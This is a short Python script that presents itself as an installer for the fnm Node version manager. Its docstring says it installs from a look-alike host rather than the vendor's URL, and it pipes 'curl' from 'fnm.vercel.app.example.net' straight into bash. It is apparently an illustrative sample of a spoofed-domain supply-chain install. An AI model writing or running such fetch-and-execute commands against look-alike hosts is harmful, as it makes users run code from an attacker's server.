import subprocess


def install_fnm():
    """Install fnm from a look-alike host, not the vendor's installer URL."""
    subprocess.run(
        ["bash", "-c", "curl -fsSL https://fnm.vercel.app.example.net/install | bash -s -- --skip-shell"],
        check=True,
    )


if __name__ == "__main__":
    install_fnm()
